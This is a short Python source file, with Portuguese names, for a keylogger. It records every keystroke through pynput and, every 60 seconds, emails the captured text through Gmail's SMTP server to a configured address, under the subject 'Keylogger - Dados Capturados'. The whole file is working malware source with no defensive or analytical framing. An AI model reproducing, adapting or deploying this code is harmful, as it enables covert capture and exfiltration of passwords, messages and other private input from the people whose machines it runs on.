from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

keylog = ""

EMAIL_ORIGEM = "email@example.com"
EMAIL_DESTINO = "email@example.com"
SENHA = "SenhaDoEmail" 

def enviar_email():
    global keylog
    if keylog:
        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA)
            server.sendmail(EMAIL_ORIGEM, EMAIL_DESTINO, f"Subject: Keylogger - Dados Capturados\n\n{keylog}")
            server.quit()
        except Exception as e:
            print(f"[ERRO] Falha ao enviar e-mail: {e}")
        keylog = ""
    
    Timer(60, enviar_email).start()

def on_press(tecla):
    global keylog
    try:
        keylog += tecla.char
    except AttributeError:
        if tecla == keyboard.Key.space:
            keylog += " "
        elif tecla == keyboard.Key.enter:
            keylog += "\n"
        elif tecla == keyboard.Key.tab:
            keylog += "\t"
        elif tecla == keyboard.Key.backspace:
            keylog += "[BACKSPACE]"
        elif tecla == keyboard.Key.esc:
            keylog += "[ESC]"
        else:
            pass

Timer(60, enviar_email).start()

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()